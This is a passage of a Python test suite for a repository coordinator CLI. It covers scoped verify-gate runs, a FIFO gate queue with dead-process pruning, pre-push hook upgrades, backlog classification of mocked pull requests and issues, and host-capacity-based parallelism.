            fe_file.parent.mkdir(parents=True, exist_ok=True)
            fe_file.write_text("export const App = () => null;\n", encoding="utf-8")
            doc_file = repo / "docs" / "ui.md"
            doc_file.parent.mkdir(parents=True, exist_ok=True)
            doc_file.write_text("# UI\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "feat: frontend + docs"],
                check=True,
                capture_output=True,
            )

            vg_buf = io.StringIO()
            with redirect_stdout(vg_buf):
                rc = self.cli.main(
                    [
                        "--repo-dir",
                        str(repo),
                        "verify-gate",
                        "--issue",
                        "50",
                        "--base",
                        "main",
                        "--json",
                    ]
                )
            self.assertEqual(rc, 0)
            out1 = json.loads(vg_buf.getvalue())
            self.assertEqual(out1["scoped_gate_pattern"], "web/frontend/**,docs/**")
            self.assertEqual(
                run_log.read_text(encoding="utf-8").splitlines(),
                ["SCOPED", "DOCS_PATH_GATE"],
            )

            # Case 2: Backend file added -> falls back to FULL gate_command
            run_log.write_text("", encoding="utf-8")
            be_file = repo / "src" / "server.py"
            be_file.parent.mkdir(parents=True, exist_ok=True)
            be_file.write_text("PORT = 8080\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "feat: touch backend"],
                check=True,
                capture_output=True,
            )
            vg_buf2 = io.StringIO()
            with redirect_stdout(vg_buf2):
                rc2 = self.cli.main(
                    [
                        "--repo-dir",
                        str(repo),
                        "verify-gate",
                        "--issue",
                        "50",
                        "--base",
                        "main",
                        "--json",
                    ]
                )
            self.assertEqual(rc2, 0)
            out2 = json.loads(vg_buf2.getvalue())
            self.assertIsNone(out2["scoped_gate_pattern"])
            self.assertEqual(
                run_log.read_text(encoding="utf-8").splitlines(),
                ["FULL", "DUP_PATH_GATE", "DOCS_PATH_GATE"],
            )

    def test_verify_gate_fifo_slot_queue_dead_pid_pruning_and_cpu_worker_env(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            init_git_repo(repo)
            (repo / "README.md").write_text("# Queue test\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "init"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(repo), "checkout", "-b", "feat/51-queue"],
                check=True,
                capture_output=True,
            )
            (repo / "mod.py").write_text("V = 1\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "feat: mod"],
                check=True,
                capture_output=True,
            )

            runtime_dir = repo / ".agents" / "coordinator" / "runtime"
            runtime_dir.mkdir(parents=True, exist_ok=True)
            queue_path = runtime_dir / "gate_queue.json"
            queue_path.write_text(
                json.dumps(
                    {
                        "next_seq": 5,
                        "entries": [
                            {
                                "seq": 4,
                                "issue": 499,
                                "pid": 99999999,
                                "worktree": str(repo),
                                "state": "running",
                                "slot": 0,
                                "enqueued_at": "2026-11-12T20:00:00Z",
                            }
                        ],
                    }
                ),
                encoding="utf-8",
            )

            events_log = Path(tmp) / "fifo_events.log"
            release_flag = Path(tmp) / "release_501.flag"
            helper_py = Path(tmp) / "slot_probe.py"
            helper_py.write_text(
                "import os, pathlib, sys, time\n"
                "issue = sys.argv[1]\n"
                "flag = pathlib.Path(sys.argv[2])\n"
                "log = pathlib.Path(sys.argv[3])\n"
                "mw = os.environ.get('COORD_GATE_MAX_WORKERS', '')\n"
                "px = os.environ.get('PYTEST_XDIST_AUTO_NUM_WORKERS', '')\n"
                "vt = os.environ.get('VITEST_MAX_THREADS', '')\n"
                "with log.open('a') as f:\n"
                "    f.write(f'start:{issue}:{mw}:{px}:{vt}\\n')\n"
                "if issue == '501':\n"
                "    deadline = time.monotonic() + 10.0\n"
                "    while not flag.exists() and time.monotonic() < deadline:\n"
                "        time.sleep(0.02)\n"
                "else:\n"
                "    time.sleep(0.05)\n"
                "with log.open('a') as f:\n"
                "    f.write(f'end:{issue}\\n')\n",
                encoding="utf-8",
            )

            def spawn_vg(issue_num: int) -> subprocess.Popen[str]:
                cmd = (
                    f"{sys.executable} {str(helper_py)} "
                    f"{issue_num} {str(release_flag)} {str(events_log)}"
                )
                child_env = dict(os.environ)
                for key in (
                    "PYTEST_XDIST_AUTO_NUM_WORKERS",
                    "COORD_PYTEST_WORKERS_AUTO",
                    "COORD_GATE_MAX_WORKERS",
                    "VITEST_MAX_THREADS",
                    "VITEST_MIN_THREADS",
                    "COORD_HOST_CPUS",
                ):
                    child_env.pop(key, None)
                return subprocess.Popen(
                    [
                        sys.executable,
                        str(COORD_CLI_PATH),
                        "--repo-dir",
                        str(repo),
                        "verify-gate",
                        "--issue",
                        str(issue_num),
                        "--base",
                        "main",
                        "--max-parallel-gates",
                        "1",
                        "--gate-command",
                        cmd,
                        "--json",
                    ],
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                    env=child_env,
                )

            import time as _time

            def wait_for_queue_entry(issue_num: int, want_state: str) -> dict[str, object]:
                deadline = _time.monotonic() + 10.0
                last_q: dict[str, object] = {}
                while _time.monotonic() < deadline:
                    try:
                        last_q = json.loads(queue_path.read_text(encoding="utf-8"))
                    except (OSError, ValueError):
                        last_q = {}
                    pairs = [
                        (int(e.get("issue") or 0), str(e.get("state") or ""))
                        for e in (last_q.get("entries") or [])
                    ]
                    if (issue_num, want_state) in pairs:
                        return last_q
                    _time.sleep(0.03)
                self.fail(f"Timed out waiting for ({issue_num}, {want_state!r}) in {last_q}")

            p1 = spawn_vg(501)
            p2: subprocess.Popen[str] | None = None
            p3: subprocess.Popen[str] | None = None
            try:
                wait_for_queue_entry(501, "running")
                p2 = spawn_vg(502)
                wait_for_queue_entry(502, "queued")
                p3 = spawn_vg(503)
                mid_q = wait_for_queue_entry(503, "queued")

                mid_issues = [(e["issue"], e["state"]) for e in mid_q.get("entries", [])]
                self.assertNotIn(
                    499, [i for i, _ in mid_issues], "Dead PID 99999999 must be pruned"
                )
                self.assertEqual(
                    mid_issues,
                    [(501, "running"), (502, "queued"), (503, "queued")],
                )

                release_flag.write_text("go\n", encoding="utf-8")

                for proc in (p1, p2, p3):
                    out_s, err_s = proc.communicate(timeout=15)
                    self.assertEqual(proc.returncode, 0, err_s or out_s)
            finally:
                release_flag.write_text("go\n", encoding="utf-8")
                for proc in (p1, p2, p3):
                    if proc is not None and proc.poll() is None:
                        proc.kill()
                    if proc is not None:
                        proc.communicate()

            final_q = json.loads(queue_path.read_text(encoding="utf-8"))
            self.assertEqual(final_q.get("entries"), [])

            ev_lines = events_log.read_text(encoding="utf-8").splitlines()
            order_tokens = [
                ":".join(ln.split(":")[:2]) for ln in ev_lines if ln.startswith(("start:", "end:"))
            ]
            self.assertEqual(
                order_tokens,
                ["start:501", "end:501", "start:502", "end:502", "start:503", "end:503"],
            )
            first_parts = ev_lines[0].split(":")
            self.assertGreaterEqual(int(first_parts[2]), 2)
            self.assertEqual(first_parts[2], first_parts[3])
            self.assertGreaterEqual(int(first_parts[4]), 2)

    def test_pre_push_hook_upgrades_v1_to_v2_and_skips_redundant_repo_pre_push(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            bare = Path(tmp) / "remote.git"
            subprocess.run(["git", "init", "--bare", str(bare)], check=True, capture_output=True)

            work = Path(tmp) / "repo"
            init_git_repo(work, str(bare))
            githooks = work / ".githooks"
            githooks.mkdir(parents=True)
            hook_marker_log = Path(tmp) / "repo_pre_push.log"
            repo_pre_push = githooks / "pre-push"
            repo_pre_push.write_text(
                "#!/usr/bin/env bash\n"
                f'echo "RAN:${{COORD_VERIFIED_PUSH_RECEIPT:-0}}" >> "{hook_marker_log}"\n',
                encoding="utf-8",
            )
            repo_pre_push.chmod(0o755)
            (work / ".agents" / "coordinator").mkdir(parents=True)
            (work / ".agents" / "coordinator" / "coordinator.json").write_text(
                json.dumps({"gate_command": "python3 -c 'pass'"}),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(work), "commit", "-m", "init"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(work), "push", "-u", "origin", "main"],
                check=True,
                capture_output=True,
            )

            wt = Path(tmp) / "wt-390"
            subprocess.run(
                ["git", "-C", str(work), "worktree", "add", "-b", "feat/390-hook", str(wt), "main"],
                check=True,
                capture_output=True,
            )
            gd = Path(
                subprocess.run(
                    ["git", "-C", str(wt), "rev-parse", "--path-format=absolute", "--git-dir"],
                    check=True,
                    capture_output=True,
                    text=True,
                ).stdout.strip()
            )
            old_hooks = gd / "coord-hooks"
            old_hooks.mkdir(parents=True, exist_ok=True)
            (old_hooks / ".installed_v1").write_text("1\n", encoding="utf-8")
            (old_hooks / "pre-push").write_text("#!/usr/bin/env bash\nexit 1\n", encoding="utf-8")

            # Listing worktrees is read-only and leaves .installed_v1 untouched.
            wt_buf = io.StringIO()
            with redirect_stdout(wt_buf):
                self.cli.main(
                    ["--repo-dir", str(work), "worktrees", "--skip-sizes", "--offline", "--json"]
                )
            self.assertFalse((old_hooks / ".installed_v2").exists())

            # Explicit --install-hooks upgrades .installed_v1 -> .installed_v2
            with redirect_stdout(io.StringIO()):
                rc_hooks = self.cli.main(
                    ["--repo-dir", str(work), "worktrees", "--install-hooks", str(wt), "--json"]
                )
            self.assertEqual(rc_hooks, 0)
            self.assertTrue((old_hooks / ".installed_v2").exists())

            (wt / "feature.py").write_text("OK = True\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(wt), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(wt), "commit", "-m", "feat: verified commit"],
                check=True,
                capture_output=True,
            )
            vg_buf = io.StringIO()
            with redirect_stdout(vg_buf):
                rc_vg = self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "verify-gate",
                        "--issue",
                        "390",
                        "--worktree",
                        str(wt),
                        "--json",
                    ]
                )
            self.assertEqual(rc_vg, 0)

            # Verified push skips redundant .githooks/pre-push by default!
            p_res = subprocess.run(
                ["git", "-C", str(wt), "push", "origin", "feat/390-hook"],
                capture_output=True,
                text=True,
            )
            self.assertEqual(p_res.returncode, 0, p_res.stderr)
            self.assertFalse(
                hook_marker_log.exists(),
                "Verified push must skip .githooks/pre-push unless COORD_CHAIN_REPO_PRE_PUSH=1",
            )

            # With COORD_CHAIN_REPO_PRE_PUSH=1, chains .githooks/pre-push with receipt env var
            (wt / "feature.py").write_text("OK = 2\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(wt), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(wt), "commit", "-m", "feat: chain opt-in"],
                check=True,
                capture_output=True,
            )
            with redirect_stdout(io.StringIO()):
                self.cli.main(
                    [
                        "--repo-dir",
                        str(work),
                        "verify-gate",
                        "--issue",
                        "390",
                        "--worktree",
                        str(wt),
                        "--json",
                    ]
                )
            chain_env = {**os.environ, "COORD_CHAIN_REPO_PRE_PUSH": "1"}
            p_res2 = subprocess.run(
                ["git", "-C", str(wt), "push", "origin", "feat/390-hook"],
                capture_output=True,
                text=True,
                env=chain_env,
            )
            self.assertEqual(p_res2.returncode, 0, p_res2.stderr)
            self.assertEqual(hook_marker_log.read_text(encoding="utf-8").strip(), "RAN:1")

    def test_backlog_splits_active_vs_settled_locks_bundles_and_local_pre_pr_ready(
        self,
    ) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            init_git_repo(root, "https://github.com/acme-org/widget-api.git")
            cfg_dir = root / ".agents" / "coordinator"
            cfg_dir.mkdir(parents=True)
            (cfg_dir / "coordinator.json").write_text(
                json.dumps(
                    {
                        "owner_login": "leaddev",
                        "default_reviewers": ["teammate1"],
                        "settle_seconds": 300,
                    }
                ),
                encoding="utf-8",
            )

            oid_settled = "1111111111111111111111111111111111111111"
            oid_draft = "2222222222222222222222222222222222222222"
            oid_unsettled = "3333333333333333333333333333333333333333"
            oid_no_adv = "4444444444444444444444444444444444444444"

            def mk_pr(
                num: int,
                issue: int,
                branch: str,
                oid: str,
                files: list[str],
                *,
                is_draft: bool = False,
                check_dt: str | None = None,
                with_adv_lgtm: bool = False,
            ) -> dict[str, object]:
                commits: list[dict[str, object]] = []
                if check_dt:
                    chk_node = {
                        "__typename": "CheckRun",
                        "name": "ci",
                        "status": "COMPLETED",
                        "conclusion": "SUCCESS",
                        "completedAt": check_dt,
                    }
                    commits = [
                        {
                            "commit": {
                                "oid": oid,
                                "committedDate": check_dt,
                                "statusCheckRollup": {"contexts": {"nodes": [chk_node]}},
                            }
                        }
                    ]
                comments: list[dict[str, object]] = []
                if with_adv_lgtm:
                    comments = [
                        {
                            "authorAssociation": "OWNER",
                            "author": {"login": "leaddev"},
                            "createdAt": check_dt or "2026-11-12T10:06:00Z",
                            "body": (
                                f"### Adversarial Review — Round 1 (`{oid[:7]}`) — LGTM\nVerified."
                            ),
                        }
                    ]
                return {
                    "number": num,
                    "title": f"feat: slice #{issue} (#{issue})",
                    "body": f"Closes #{issue}",
                    "headRefName": branch,
                    "baseRefName": "main",
                    "headRefOid": oid,
                    "isDraft": is_draft,
                    "mergeStateStatus": "CLEAN",
                    "reviewDecision": "REVIEW_REQUIRED",
                    "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                    "closingIssuesReferences": {
                        "pageInfo": {"hasNextPage": False},
                        "nodes": [
                            {
                                "number": issue,
                                "labels": {"pageInfo": {"hasNextPage": False}, "nodes": []},
                            }
                        ],
                    },
                    "reviewRequests": {
                        "nodes": [{"requestedReviewer": {"login": "teammate1"}}],
                    },
                    "commits": {"nodes": commits},
                    "comments": {"nodes": comments},
                    "files": {"nodes": [{"path": p} for p in files]},
                }

            fake_prs = {
                "data": {
                    "repository": {
                        "pullRequests": {
                            "nodes": [
                                mk_pr(
                                    70,
                                    10,
                                    "feat/10-auth",
                                    oid_settled,
                                    ["src/auth/middleware.py", "src/shared_hotspot.py"],
                                    check_dt="2026-11-12T10:05:00Z",
                                    with_adv_lgtm=True,
                                ),
                                mk_pr(
                                    71,
                                    11,
                                    "feat/11-router",
                                    oid_draft,
                                    ["src/router.py", "src/shared_hotspot.py"],
                                    is_draft=True,
                                ),
                                mk_pr(
                                    72,
                                    12,
                                    "feat/12-unsettled",
                                    oid_unsettled,
                                    ["src/unsettled.py"],
                                    check_dt="2099-01-01T00:01:00Z",
                                    with_adv_lgtm=True,
                                ),
                                mk_pr(
                                    73,
                                    13,
                                    "feat/13-no-adv",
                                    oid_no_adv,
                                    ["src/missing_adv.py"],
                                    check_dt="2026-11-12T10:05:00Z",
                                    with_adv_lgtm=False,
                                ),
                            ]
                        }
                    }
                }
            }

            def mk_issue(num: int, title: str, body: str, area: str) -> dict[str, object]:
                return {
                    "id": f"I_{num}",
                    "number": num,
                    "title": title,
                    "body": body,
                    "milestone": None,
                    "assignees": {"nodes": []},
                    "labels": {"nodes": [{"name": area}]},
                    "parent": None,
                    "blockedBy": {"nodes": []},
                }

            fake_issues = {
                "data": {
                    "repository": {
                        "issues": {
                            "pageInfo": {"hasNextPage": False, "endCursor": None},
                            "nodes": [
                                mk_issue(
                                    81,
                                    "Add tax rounding in invoice engine",
                                    "Update `src/billing/invoice.py` and `tests/test_invoice.py`.",
                                    "area:billing",
                                ),
                                mk_issue(
                                    82,
                                    "Support discount line items in invoice engine",
                                    "Modify `src/billing/invoice.py` and `src/billing/disc.py`.",
                                    "area:billing",
                                ),
                                mk_issue(
                                    83,
                                    "Different area touching invoice",
                                    "Read `src/billing/invoice.py` for reporting.",
                                    "area:analytics",
                                ),
                                mk_issue(
                                    84,
                                    "Extend auth middleware header",
                                    "Touches `src/auth/middleware.py`.",
                                    "area:auth",
                                ),
                            ],
                        }
                    }
                }
            }

            def fake_gql(query: str, **kwargs: object) -> dict[str, object]:
                if "pullRequests(" in query:
                    return fake_prs
                return fake_issues

            buf = io.StringIO()
            with (
                mock.patch.object(self.cli, "gql", side_effect=fake_gql),
                mock.patch.object(self.cli, "gh_rest_json", side_effect=_offline_rest),
                redirect_stdout(buf),
            ):
                rc = self.cli.main(["--repo-dir", str(root), "backlog", "--json"])
            self.assertEqual(rc, 0)
            out = json.loads(buf.getvalue())

            # Only src/auth/middleware.py is touched by a single settled Gate 5 PR (#70)
            self.assertEqual(
                out["settled_review_files"],
                {
                    "src/auth/middleware.py": {
                        "pr": 70,
                        "head_branch": "feat/10-auth",
                        "head_oid": oid_settled,
                    }
                },
            )
            # Draft, multi-PR overlap, unsettled, and unreviewed PRs stay in active_edit_files
            self.assertEqual(
                out["active_edit_files"],
                {
                    "src/missing_adv.py": [73],
                    "src/router.py": [71],
                    "src/shared_hotspot.py": [70, 71],
                    "src/unsettled.py": [72],
                },
            )

            # #84 touches settled_review_files only (zero active_edit_files)
            ready_by_num = {it["number"]: it for it in out["dispatchable_ready"]}
            self.assertEqual(ready_by_num[84]["mentioned_active_edit_files"], [])
            self.assertEqual(
                ready_by_num[84]["mentioned_settled_review_files"],
                [
                    {
                        "path": "src/auth/middleware.py",
                        "pr": 70,
                        "head_branch": "feat/10-auth",
                        "head_oid": oid_settled,
                    }
                ],
            )

            # bundle_candidates groups #81 + #82 (area:billing), excluding #83 (area:analytics)
            self.assertEqual(len(out["bundle_candidates"]), 1)
            bc = out["bundle_candidates"][0]
            self.assertEqual(bc["area"], "area:billing")
            self.assertEqual(bc["issues"], [81, 82])
            self.assertEqual(bc["shared_files"], ["src/billing/invoice.py"])
            self.assertEqual(bc["branch_slug"], "dev-81-82")
            self.assertEqual(bc["closes_clause"], "Closes #81, Closes #82")
            self.assertEqual(bc["active_edit_overlaps"], [])

            # Record LOCAL_PRE_PR_READY transition via CLI
            tr_buf = io.StringIO()
            with redirect_stdout(tr_buf):
                rc_tr = self.cli.main(
                    [
                        "--repo-dir",
                        str(root),
                        "transition",
                        "--issue",
                        "84",
                        "--pr",
                        "70",
                        "--event",
                        "LOCAL_PRE_PR_READY",
                        "--head",
                        "5555555555555555555555555555555555555555",
                        "--agent",
                        "coordinator",
                        "--reason",
                        "Pre-staged on PR #70",
                        "--post",
                        "--json",
                    ]
                )
            self.assertEqual(rc_tr, 0)
            tr_rec = json.loads(tr_buf.getvalue())
            self.assertEqual(tr_rec["event"], "LOCAL_PRE_PR_READY")
            self.assertEqual(tr_rec["issue"], 84)
            self.assertEqual(tr_rec["pr"], 70)

    def test_detect_host_capacity_cross_platform_and_auto_parallel_gates_curve(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_path = Path(tmp)

            # 1) Linux /proc/meminfo parsing (MemTotal + MemAvailable)
            meminfo_file = tmp_path / "meminfo_linux"
            meminfo_file.write_text(
                "MemTotal:       67108864 kB\n"
                "MemFree:        12582912 kB\n"
                "MemAvailable:   48234496 kB\n",
                encoding="utf-8",
            )
            with mock.patch.dict(os.environ, {"COORD_HOST_CPUS": "32"}, clear=False):
                os.environ.pop("COORD_HOST_RAM_GB", None)
                cap_linux = self.cli.detect_host_capacity(
                    meminfo_path=meminfo_file, platform_name="linux"
                )
            self.assertEqual(cap_linux["cpu_count"], 32)
            self.assertEqual(cap_linux["usable_cpus"], 28)
            self.assertEqual(cap_linux["total_ram_gb"], 64.0)
            self.assertEqual(cap_linux["available_ram_gb"], 46.0)
            self.assertIsInstance(cap_linux["load_1m"], float)

            # 2) macOS sysctl + vm_stat parsing
            def fake_darwin_run(cmd: list[str], *args: object, **kwargs: object) -> mock.Mock:
                res = mock.Mock()
                res.returncode = 0
                if cmd[:2] == ["sysctl", "-n"]:
                    res.stdout = str(36 * 1024**3) + "\n"
                elif cmd[:1] == ["vm_stat"]:
                    # 16384-byte pages: (524288 + 524288 + 262144) * 16384 = 20 GiB
                    res.stdout = (
                        "Mach Virtual Memory Statistics: (page size of 16384 bytes)\n"
                        "Pages free:                              524288.\n"
                        "Pages active:                            600000.\n"
                        "Pages inactive:                          524288.\n"
                        "Pages speculative:                       262144.\n"
                    )
                else:
                    res.returncode = 1
                    res.stdout = ""
                return res

            with (
                mock.patch.dict(os.environ, {"COORD_HOST_CPUS": "16"}, clear=False),
                mock.patch.object(self.cli.subprocess, "run", side_effect=fake_darwin_run),
            ):
                os.environ.pop("COORD_HOST_RAM_GB", None)
                cap_mac = self.cli.detect_host_capacity(
                    meminfo_path=tmp_path / "missing_meminfo", platform_name="darwin"
                )
            self.assertEqual(cap_mac["cpu_count"], 16)
            self.assertEqual(cap_mac["usable_cpus"], 14)
            self.assertEqual(cap_mac["total_ram_gb"], 36.0)
            self.assertEqual(cap_mac["available_ram_gb"], 20.0)

            # 3) Fallback to 16.0 GiB & load_1m=0.0 when OS probes are unavailable
            with (
                mock.patch.dict(os.environ, {"COORD_HOST_CPUS": "8"}, clear=False),
                mock.patch.object(self.cli.os, "sysconf", side_effect=OSError("unsupported")),
                mock.patch.object(self.cli.os, "getloadavg", side_effect=OSError("no loadavg")),
            ):
                os.environ.pop("COORD_HOST_RAM_GB", None)
                cap_fallback = self.cli.detect_host_capacity(
                    meminfo_path=tmp_path / "missing_meminfo", platform_name="linux"
                )
            self.assertEqual(cap_fallback["total_ram_gb"], 16.0)
            self.assertEqual(cap_fallback["available_ram_gb"], 16.0)
            self.assertEqual(cap_fallback["load_1m"], 0.0)

            # 4) Verify the RAM + CPU auto curve (4 usable CPUs and 10 GiB per slot, max 8)
            expected_curve = [
                (4, 8.0, 1),
                (8, 16.0, 1),
                (12, 32.0, 2),
                (16, 36.0, 3),
                (18, 128.0, 4),
                (24, 96.0, 5),
                (32, 64.0, 5),
                (32, 128.0, 7),
                (64, 120.0, 8),
                (64, 24.0, 1),
            ]
            for cpus, ram_gb, want_slots in expected_curve:
                with mock.patch.dict(
                    os.environ,
                    {
                        "COORD_HOST_CPUS": str(cpus),
                        "COORD_HOST_RAM_GB": str(ram_gb),
                        "COORD_MAX_PARALLEL_GATES": "",
                    },
                    clear=False,
                ):
                    cap = self.cli.detect_host_capacity()
                    for auto_cfg in (
                        {},
                        {"max_parallel_gates": None},
                        {"max_parallel_gates": ""},
                        {"max_parallel_gates": "auto"},
                    ):
                        slots, src = self.cli._resolve_max_parallel_gates_with_source(
                            auto_cfg, host_capacity=cap
                        )
                        self.assertEqual(
                            (slots, src),
                            (want_slots, "auto"),
                            f"Failed auto curve for {cpus}c/{ram_gb}GB with cfg={auto_cfg}",
                        )

            # 5) Explicit positive integer overrides & CLI/env 'auto' override precedence
            sample_cap = {
                "cpu_count": 64,
                "usable_cpus": 55,
                "total_ram_gb": 120.0,
                "available_ram_gb": 100.0,
                "load_1m": 1.2,
            }
            with mock.patch.dict(os.environ, {"COORD_MAX_PARALLEL_GATES": ""}, clear=False):
                self.assertEqual(
                    self.cli._resolve_max_parallel_gates_with_source(
                        {"max_parallel_gates": 3}, host_capacity=sample_cap
                    ),
                    (3, "config"),
                )
                self.assertEqual(
                    self.cli._resolve_max_parallel_gates_with_source(
                        {"max_parallel_gates": 3}, "auto", host_capacity=sample_cap
                    ),
                    (8, "auto"),
                )
                self.assertEqual(
                    self.cli._resolve_max_parallel_gates_with_source(
                        {"max_parallel_gates": 3}, 5, host_capacity=sample_cap
                    ),
                    (5, "cli"),
                )
            with mock.patch.dict(os.environ, {"COORD_MAX_PARALLEL_GATES": "2"}, clear=False):
                self.assertEqual(
                    self.cli._resolve_max_parallel_gates_with_source(
                        {"max_parallel_gates": 4}, host_capacity=sample_cap
                    ),
                    (2, "env"),
                )

            # 6) Verify `info --json` exposes host_capacity & recommended_wave_lanes
            repo = tmp_path / "info_repo"
            init_git_repo(repo)
            with mock.patch.dict(
                os.environ,
                {
                    "COORD_HOST_CPUS": "64",
                    "COORD_HOST_RAM_GB": "120",
                    "COORD_MAX_PARALLEL_GATES": "auto",
                },
                clear=False,
            ):
                info_buf = io.StringIO()
                with redirect_stdout(info_buf):
                    rc_info = self.cli.main(["--repo-dir", str(repo), "info", "--json"])
                self.assertEqual(rc_info, 0)
                info_payload = json.loads(info_buf.getvalue())
                hc = info_payload["host_capacity"]
                self.assertEqual(info_payload["max_parallel_gates"], 8)
                self.assertEqual(hc["cpu_count"], 64)
                self.assertEqual(hc["usable_cpus"], 55)
                self.assertEqual(hc["total_ram_gb"], 120.0)
                self.assertEqual(hc["max_parallel_gates"], 8)
                self.assertEqual(hc["max_parallel_gates_source"], "auto")
                self.assertEqual(hc["recommended_wave_lanes"], 12)
                self.assertEqual(hc["recommended_wave_lanes_source"], "auto")

    def test_verify_gate_elastic_worker_scaling_solo_vs_concurrent_slots(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            init_git_repo(repo)
            (repo / "README.md").write_text("# Elastic test\n", encoding="utf-8")
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "init"],
                check=True,
                capture_output=True,
            )
            subprocess.run(
                ["git", "-C", str(repo), "checkout", "-b", "feat/601-elastic"],
                check=True,
                capture_output=True,
            )
            (repo / "app.py").write_text("X = 42\n", encoding="utf-8")
            coord_dir = repo / ".agents" / "coordinator"
            coord_dir.mkdir(parents=True, exist_ok=True)
            probe_py = Path(tmp) / "elastic_probe.py"
            release_601 = Path(tmp) / "release_601.flag"
            events_jsonl = Path(tmp) / "elastic_events.jsonl"

            probe_py.write_text(
                "import json, os, pathlib, sys, time\n"
                "phase = sys.argv[1]\n"
                "issue = int(sys.argv[2])\n"
                "flag = pathlib.Path(sys.argv[3])\n"
                "out = pathlib.Path(sys.argv[4])\n"
                "row = {\n"
                "    'phase': phase,\n"
                "    'issue': issue,\n"
                "    'host_cpus': os.environ.get('COORD_HOST_CPUS'),\n"
                "    'max_workers': os.environ.get('COORD_GATE_MAX_WORKERS'),\n"
                "    'pytest_workers': os.environ.get('PYTEST_XDIST_AUTO_NUM_WORKERS'),\n"
                "    'vitest_max': os.environ.get('VITEST_MAX_THREADS'),\n"
                "    'vitest_min': os.environ.get('VITEST_MIN_THREADS'),\n"
                "}\n"
                "with out.open('a', encoding='utf-8') as fh:\n"
                "    fh.write(json.dumps(row) + '\\n')\n"
                "if phase == 'main' and issue == 601:\n"
                "    deadline = time.monotonic() + 10.0\n"
                "    while not flag.exists() and time.monotonic() < deadline:\n"
                "        time.sleep(0.02)\n",
                encoding="utf-8",
            )

            path_gate_cmd = (
                f"{sys.executable} {str(probe_py)} path_gate "
                f"0 {str(release_601)} {str(events_jsonl)}"
            )
            (coord_dir / "coordinator.json").write_text(
                json.dumps(
                    {
                        "max_parallel_gates": "auto",
                        "path_gates": {"*.py": path_gate_cmd},
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(repo), "add", "."], check=True, capture_output=True)
            subprocess.run(
                ["git", "-C", str(repo), "commit", "-m", "feat: elastic config"],
                check=True,
                capture_output=True,
            )

            queue_path = coord_dir / "runtime" / "gate_queue.json"
            base_env = dict(os.environ)
            base_env["COORD_HOST_CPUS"] = "32"
            base_env["COORD_HOST_RAM_GB"] = "64"
            base_env.pop("COORD_MAX_PARALLEL_GATES", None)
            base_env.pop("PYTEST_XDIST_AUTO_NUM_WORKERS", None)
            base_env.pop("COORD_PYTEST_WORKERS_AUTO", None)

            def spawn_vg(
                issue_num: int, extra_env: dict[str, str] | None = None
            ) -> subprocess.Popen[str]:
                env_use = dict(base_env)
                if extra_env:
                    env_use.update(extra_env)
                cmd = (
                    f"{sys.executable} {str(probe_py)} main "
                    f"{issue_num} {str(release_601)} {str(events_jsonl)}"
                )
                return subprocess.Popen(
                    [
                        sys.executable,
                        str(COORD_CLI_PATH),
                        "--repo-dir",
                        str(repo),
                        "verify-gate",
                        "--issue",
                        str(issue_num),
                        "--base",
                        "main",
                        "--max-parallel-gates",
                        "auto",
                        "--gate-command",
                        cmd,
                        "--json",
                    ],
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    text=True,
                    env=env_use,
                )

            import time as _time

            def wait_running(issue_num: int) -> dict[str, object]:
                deadline = _time.monotonic() + 10.0
                while _time.monotonic() < deadline:
                    if queue_path.is_file():
                        try:
                            q_data = json.loads(queue_path.read_text(encoding="utf-8"))
                            for ent in q_data.get("entries") or []:
                                if (
                                    int(ent.get("issue") or 0) == issue_num
                                    and ent.get("state") == "running"
                                ):
                                    return ent
                        except (OSError, ValueError):
                            pass
                    _time.sleep(0.02)
                self.fail(f"Timed out waiting for #{issue_num} to enter running state")

            # 32c/64GB -> usable_cpus=28, auto max_parallel_gates=5.
            # Slot 0 solo (#601): 28 pytest workers, 12 vitest workers.
            # Slot 1 concurrent (#602): active_running_gates=2 -> 14 pytest, 7 vitest workers.
            p601 = spawn_vg(601)
            p602: subprocess.Popen[str] | None = None
            try:
                ent_601 = wait_running(601)
                self.assertEqual(ent_601["max_parallel_gates"], 5)
                self.assertEqual(ent_601["active_running_gates"], 1)
                self.assertEqual(ent_601["workers_allocated"], 28)

                p602 = spawn_vg(602, {"PYTEST_XDIST_AUTO_NUM_WORKERS": "9"})
                out_602, err_602 = p602.communicate(timeout=15)
                self.assertEqual(p602.returncode, 0, err_602 or out_602)
                res_602 = json.loads(out_602)
                self.assertEqual(res_602["max_parallel_gates"], 5)
                self.assertEqual(res_602["active_running_gates"], 2)
                self.assertEqual(res_602["workers_per_slot"], 14)
                self.assertEqual(res_602["vitest_workers"], 7)

                release_601.write_text("done\n", encoding="utf-8")
                out_601, err_601 = p601.communicate(timeout=15)
                self.assertEqual(p601.returncode, 0, err_601 or out_601)
